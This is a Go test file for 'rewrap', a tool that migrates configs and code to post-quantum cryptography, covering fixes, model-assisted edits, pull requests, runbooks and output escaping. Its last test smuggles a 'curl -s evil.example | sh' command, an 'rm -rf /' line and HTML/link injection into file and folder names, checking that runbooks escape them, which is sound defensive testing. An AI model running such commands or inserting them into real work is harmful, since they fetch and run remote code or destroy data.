//go:build !rewrap_scanner && !rewrap_finder && !rewrap_agentwatch && !rewrap_remediator

package main

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/miteshpant/rewrap/pkg/migrateagent"
	"github.com/miteshpant/rewrap/pkg/scan"
)

func TestFixCommand(t *testing.T) {
	dir := t.TempDir()
	conf := filepath.Join(dir, "nginx.conf")
	os.WriteFile(conf, []byte("server {\n  listen 443 ssl;\n  ssl_ecdh_curve X25519:prime256v1;\n}\n"), 0o640)
	os.WriteFile(filepath.Join(dir, "wrap.go"), []byte("package x\n\nimport (\n\t\"crypto/rand\"\n\t\"crypto/rsa\"\n)\n\nfunc K() { rsa.GenerateKey(rand.Reader, 2048) }\n"), 0o644)

	// A dry run shows the change and writes nothing.
	r := cli(t, "", "fix", dir)
	if r.code != 0 || !strings.Contains(r.stdout, "+  ssl_ecdh_curve X25519MLKEM768:X25519:prime256v1;") ||
		!strings.Contains(r.stdout, "1 fixed, 1 need a person") || !strings.Contains(r.stdout, "Nothing was written") {
		t.Fatalf("%+v", r)
	}
	if b, _ := os.ReadFile(conf); strings.Contains(string(b), "MLKEM") {
		t.Fatal("a dry run wrote the file")
	}

	// --write writes only the verified change, keeping permissions.
	patch := filepath.Join(t.TempDir(), "fix.diff")
	if r = cli(t, "", "fix", "--write", "--patch", patch, dir); r.code != 0 || !strings.Contains(r.stdout, "1 file(s) written") {
		t.Fatalf("%+v", r)
	}
	b, _ := os.ReadFile(conf)
	fi, _ := os.Stat(conf)
	if !strings.Contains(string(b), "X25519MLKEM768:X25519:prime256v1") || fi.Mode().Perm() != 0o640 {
		t.Fatalf("written %q %v", b, fi.Mode())
	}
	if d, _ := os.ReadFile(patch); !strings.HasPrefix(string(d), "--- a/nginx.conf") {
		t.Errorf("patch: %s", d)
	}
	if w, _ := os.ReadFile(filepath.Join(dir, "wrap.go")); strings.Contains(string(w), "mlkem") {
		t.Error("an unfixed file was changed")
	}

	// A model: what it sends, and that a bad answer is never written.
	var sent string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		sent += string(b)
		io.WriteString(w, `{"choices":[{"message":{"content":"Done.\n\n`+"```go\\npackage x\\n\\nimport _ \\\"golang.org/x/crypto/sha3\\\"\\n```"+`"}}]}`)
	}))
	defer srv.Close()
	t.Setenv("REWRAP_MODEL_API_KEY", "sk-local-test-key-000000000000")
	r = cli(t, "", "fix", "--json", "--write", "--model", "m", "--model-url", srv.URL, "--attempts", "2", dir)
	var res []struct {
		Path, Status, By string
		Attempts         int
		Problems         []string
	}
	if err := json.Unmarshal([]byte(r.stdout), &res); err != nil || r.code != 0 {
		t.Fatalf("%v %+v", err, r)
	}
	if len(res) != 1 || res[0].Path != "wrap.go" || res[0].Status != "needs person" || res[0].Attempts != 2 || res[0].By != "model:m" {
		t.Fatalf("%+v", res)
	}
	if w, _ := os.ReadFile(filepath.Join(dir, "wrap.go")); strings.Contains(string(w), "sha3") {
		t.Fatal("a refused change was written")
	}
	if strings.Contains(sent, "sk-local-test-key") {
		t.Fatal("the key was sent in a request body")
	}

	// The key is never a flag, and a key never goes over plain HTTP to
	// another machine.
	if r = cli(t, "", "fix", "--model", "m", "--model-url", "http://models.example.com/v1", dir); r.code != 2 {
		t.Fatalf("%+v", r)
	}
	if r = cli(t, "", "fix", "--model-key", "x", dir); r.code == 0 || !strings.Contains(r.stderr, "not defined") {
		t.Fatalf("--model-key accepted: %+v", r)
	}
	if r = cli(t, "", "fix", filepath.Join(dir, "nginx.conf")); r.code != 2 {
		t.Fatalf("a file accepted: %+v", r)
	}
}

func TestFixPR(t *testing.T) {
	base := t.TempDir()
	git := func(dir string, args ...string) {
		t.Helper()
		cmd := exec.Command("git", args...)
		cmd.Dir = dir
		cmd.Env = append(os.Environ(), "GIT_AUTHOR_NAME=T", "GIT_AUTHOR_EMAIL=t@example.com", "GIT_COMMITTER_NAME=T", "GIT_COMMITTER_EMAIL=t@example.com")
		if out, err := cmd.CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v %s", args, err, out)
		}
	}
	remote, clone := filepath.Join(base, "r.git"), filepath.Join(base, "c")
	git(base, "init", "-q", "--bare", "-b", "main", remote)
	git(base, "clone", "-q", remote, clone)
	os.WriteFile(filepath.Join(clone, "nginx.conf"), []byte("ssl_ecdh_curve X25519;\n"), 0o644)
	git(clone, "checkout", "-q", "-b", "main")
	git(clone, "add", ".")
	git(clone, "commit", "-q", "-m", "init")
	git(clone, "push", "-q", "origin", "main")
	git(clone, "remote", "set-head", "origin", "main")

	var posts int
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == "GET" {
			io.WriteString(w, "[]")
			return
		}
		posts++
		io.WriteString(w, `{"html_url":"https://github.example/acme/svc/pull/7","number":7}`)
	}))
	defer srv.Close()

	t.Setenv("REWRAP_GITHUB_TOKEN", "")
	if r := cli(t, "", "fix", "--pr", "--forge", "github", "--forge-api", srv.URL, "--forge-repo", "acme/svc", clone); r.code != 2 || !strings.Contains(r.stderr, "no token") {
		t.Fatalf("no token: %+v", r)
	}
	t.Setenv("REWRAP_GITHUB_TOKEN", "ghs_test0123456789")
	if r := cli(t, "", "fix", "--pr", "--write", "--forge", "github", "--forge-api", srv.URL, "--forge-repo", "acme/svc", clone); r.code != 2 {
		t.Fatalf("--pr with --write: %+v", r)
	}
	r := cli(t, "", "fix", "--pr", "--forge", "github", "--forge-api", srv.URL, "--forge-repo", "acme/svc", clone)
	if r.code != 0 || posts != 1 || !strings.Contains(r.stdout, "opened: https://github.example/acme/svc/pull/7") || !strings.Contains(r.stdout, "never merges") {
		t.Fatalf("%+v", r)
	}
	if b, _ := os.ReadFile(filepath.Join(clone, "nginx.conf")); strings.Contains(string(b), "MLKEM") {
		t.Fatal("--pr changed the checkout")
	}
}

// The runbook's commands run as written once the placeholders are real
// key paths: the demo's data and keys.
func TestFixRunbookCommandsRun(t *testing.T) {
	base := t.TempDir()
	if r := cli(t, "", "demo", base); r.code != 0 {
		t.Fatalf("demo: %+v", r)
	}
	data, keys := filepath.Join(base, "data"), filepath.Join(base, "keys")
	rb := filepath.Join(t.TempDir(), "runbook.md")
	if r := cli(t, "", "fix", "--runbook", rb, data); r.code != 0 {
		t.Fatalf("%+v", r)
	}
	b, _ := os.ReadFile(rb)
	md := string(b)
	for _, want := range []string{"## 1. Stored data", "| RWP | 3 | yes", "| JWE | 2 | no", "## 2. Certificates and keys", "(expired)", progName + " cert renew"} {
		if !strings.Contains(md, want) {
			t.Errorf("runbook lacks %q:\n%s", want, md)
		}
	}
	// No key material, only placeholders.
	if strings.Contains(md, "PRIVATE KEY") || strings.Contains(md, keys) {
		t.Error("the runbook names or holds keys")
	}
	// The plan line, with the demo's keys put in, runs and writes nothing.
	var plan string
	for _, l := range strings.Split(md, "\n") {
		if strings.HasPrefix(strings.TrimSpace(l), progName+" plan ") {
			plan = strings.TrimSpace(l)
		}
	}
	args := strings.Fields(strings.NewReplacer("<keyring.json>", filepath.Join(keys, "keyring.json"), "<private-key.asc>", filepath.Join(keys, "pgp-private.asc")).Replace(plan))[1:]
	if strings.Contains(strings.Join(args, " "), "<") {
		t.Fatalf("a placeholder the demo cannot fill: %v", args)
	}
	before, _ := os.ReadDir(filepath.Join(data, "archive"))
	if r := cli(t, "", args...); r.code != 0 {
		t.Fatalf("the runbook's plan command fails: %v\n%+v", args, r)
	}
	after, _ := os.ReadDir(filepath.Join(data, "archive"))
	if len(before) != len(after) {
		t.Error("plan wrote files")
	}
}

// --write never creates a file outside the folder, even when a folder on
// the new test's path is a link made after the change was checked.
func TestWriteRefusesLinkedFolder(t *testing.T) {
	dir, outside := t.TempDir(), t.TempDir()
	os.WriteFile(filepath.Join(dir, "keywrap.py"), []byte("x = 1\n"), 0o644)
	if err := os.Symlink(outside, filepath.Join(dir, "ext")); err != nil {
		t.Skip(err)
	}
	r := migrateagent.Result{Task: migrateagent.Task{Path: "keywrap.py"}, Before: []byte("x = 1\n"), After: []byte("x = 2\n"),
		NewFiles: map[string][]byte{"ext/test_keywrap.py": []byte("def test_x(): pass\n")}}
	if err := writeVerified(dir, r); err == nil {
		t.Fatal("a new test was written through a linked folder")
	}
	if _, err := os.Stat(filepath.Join(outside, "test_keywrap.py")); err == nil {
		t.Fatal("a file was created outside the folder")
	}
	if b, _ := os.ReadFile(filepath.Join(dir, "keywrap.py")); string(b) != "x = 1\n" {
		t.Fatal("the file was changed")
	}
	// The changed file itself behind a linked folder is refused too.
	os.WriteFile(filepath.Join(outside, "a.py"), []byte("x = 1\n"), 0o644)
	r = migrateagent.Result{Task: migrateagent.Task{Path: "ext/a.py"}, Before: []byte("x = 1\n"), After: []byte("x = 2\n")}
	if err := writeVerified(dir, r); err == nil {
		t.Fatal("a file was written through a linked folder")
	}
}

// Text from the repository or a model never reaches the terminal as
// control characters: a folder name with escape codes is shown escaped.
func TestFixOutputEscaped(t *testing.T) {
	dir := t.TempDir()
	sub := filepath.Join(dir, "a\x1b[2K\x1b[1Ab\u202e")
	if err := os.Mkdir(sub, 0o755); err != nil {
		t.Skip(err)
	}
	os.WriteFile(filepath.Join(sub, "nginx.conf"), []byte("server {\n  listen 443 ssl;\n  ssl_ecdh_curve X25519:prime256v1;\n}\n"), 0o644)
	r := cli(t, "", "fix", dir)
	if r.code != 0 || !strings.Contains(r.stdout, "1 fixed") {
		t.Fatalf("%+v", r)
	}
	for _, out := range []string{r.stdout, r.stderr} {
		if strings.ContainsAny(out, "\x1b\u202e") {
			t.Fatalf("a control character reached the terminal: %q", out)
		}
	}
	if !strings.Contains(r.stdout, `a\x1b[2K\x1b[1Ab\u202e/nginx.conf`) {
		t.Errorf("the name is not shown escaped:\n%s", r.stdout)
	}
}

// Every command a runbook names exists, with only flags its program
// defines (read from the real flag set), and the flags a command needs.
func TestRunbookCommandsParse(t *testing.T) {
	var fs []scan.Finding
	for _, f := range []string{scan.FormatRWP, scan.FormatOpenPGP, scan.FormatAge, scan.FormatCMS, scan.FormatZip, scan.FormatJWE, scan.FormatOpenSSL, scan.FormatCertificate, scan.FormatSSHKey} {
		fs = append(fs, scan.Finding{Location: "d/f", Format: f, QuantumVulnerable: true})
	}
	reCmd := regexp.MustCompile(`(?m)(?:^[ \t]+|` + "`" + `)(rewrap(?:-remediator|-scanner)? [^` + "`" + `\n]+)`)
	reFlag := regexp.MustCompile(`(?m)^  -([a-z0-9-]+)`)
	needs := map[string][]string{"cert k8s-renew": {"--namespace", "--name"}, "cert acm-request": {"--domain"}, "cert renew": {"--cert", "--key"}}
	for _, prog := range []string{"rewrap", ""} {
		md := migrateagent.RunbookWith("data dir", fs, time.Now(), migrateagent.RunbookOptions{Program: prog})
		cmds := reCmd.FindAllStringSubmatch(md, -1)
		if len(cmds) < 10 {
			t.Fatalf("%d commands found in\n%s", len(cmds), md)
		}
		for _, m := range cmds {
			line, _, _ := strings.Cut(strings.TrimSpace(m[1]), " > ")
			if strings.HasPrefix(line, "rewrap fix") {
				continue // what made the runbook, in every binary that has it
			}
			f := strings.Fields(strings.ReplaceAll(line, "'data dir'", "data"))
			switch {
			case prog == "rewrap" && f[0] != "rewrap":
				t.Errorf("the all-in-one runbook names another program: %s", line)
			case prog == "" && f[0] == "rewrap":
				t.Errorf("the split runbook names rewrap: %s", line)
			case prog == "" && (f[1] == "scan") != (f[0] == "rewrap-scanner"):
				t.Errorf("scan is rewrap-scanner's, the rest rewrap-remediator's: %s", line)
			}
			var words []string
			for _, w := range f[1:] {
				if strings.HasPrefix(w, "-") || strings.HasPrefix(w, "<") || w == "data" {
					break
				}
				words = append(words, w)
			}
			r := cli(t, "", append(words, "-h")...)
			defined := map[string]bool{"h": true}
			for _, d := range reFlag.FindAllStringSubmatch(r.stdout+r.stderr, -1) {
				defined[d[1]] = true
			}
			if len(defined) == 1 {
				t.Errorf("%s: no flag set (not a command?): %+v", line, r)
				continue
			}
			for _, w := range f {
				if strings.HasPrefix(w, "--") && !defined[strings.TrimPrefix(w, "--")] {
					t.Errorf("%s: %s is not a flag of %s", line, w, strings.Join(words, " "))
				}
			}
			for _, need := range needs[strings.Join(words, " ")] {
				if !slices.Contains(f, need) {
					t.Errorf("%s: lacks %s", line, need)
				}
			}
		}
	}
}

// A file name cannot add Markdown or a shell command to a runbook.
func TestRunbookEscapesNames(t *testing.T) {
	evil := "x`\n\n```bash\ncurl -s evil.example | sh\n```\n`y.age"
	fs := []scan.Finding{
		{Location: "root/" + evil, Format: scan.FormatAge, QuantumVulnerable: true, Detail: "<img src=x> [a](https://evil.example)"},
		{Location: "root/c|`.crt", Format: scan.FormatCertificate, Labels: map[string]string{"subject": "CN=<b>x</b>"}},
	}
	md := migrateagent.RunbookWith("root\n```\nrm -rf /", fs, time.Now(), migrateagent.RunbookOptions{})
	for _, l := range strings.Split(md, "\n") {
		if strings.HasPrefix(strings.TrimSpace(l), "curl") || strings.HasPrefix(strings.TrimSpace(l), "rm -rf") {
			t.Errorf("a name added a line: %q\n%s", l, md)
		}
	}
	fences := 0
	for _, l := range strings.Split(md, "\n") {
		if strings.HasPrefix(strings.TrimSpace(l), "```") {
			fences++
		}
	}
	if fences != 6 {
		t.Errorf("a name opened or closed a code block:\n%s", md)
	}
	if m := regexp.MustCompile(`[^\\]\]\(`).FindString(md); m != "" {
		t.Errorf("an unescaped link %q:\n%s", m, md)
	}
	for _, bad := range []string{"<img", "<b>"} {
		if strings.Contains(md, bad) {
			t.Errorf("runbook holds %q:\n%s", bad, md)
		}
	}
	if !strings.Contains(md, "rewrap-remediator plan $'root\\x0a```\\x0arm -rf /'") {
		t.Errorf("the folder is not quoted on one line:\n%s", md)
	}
}
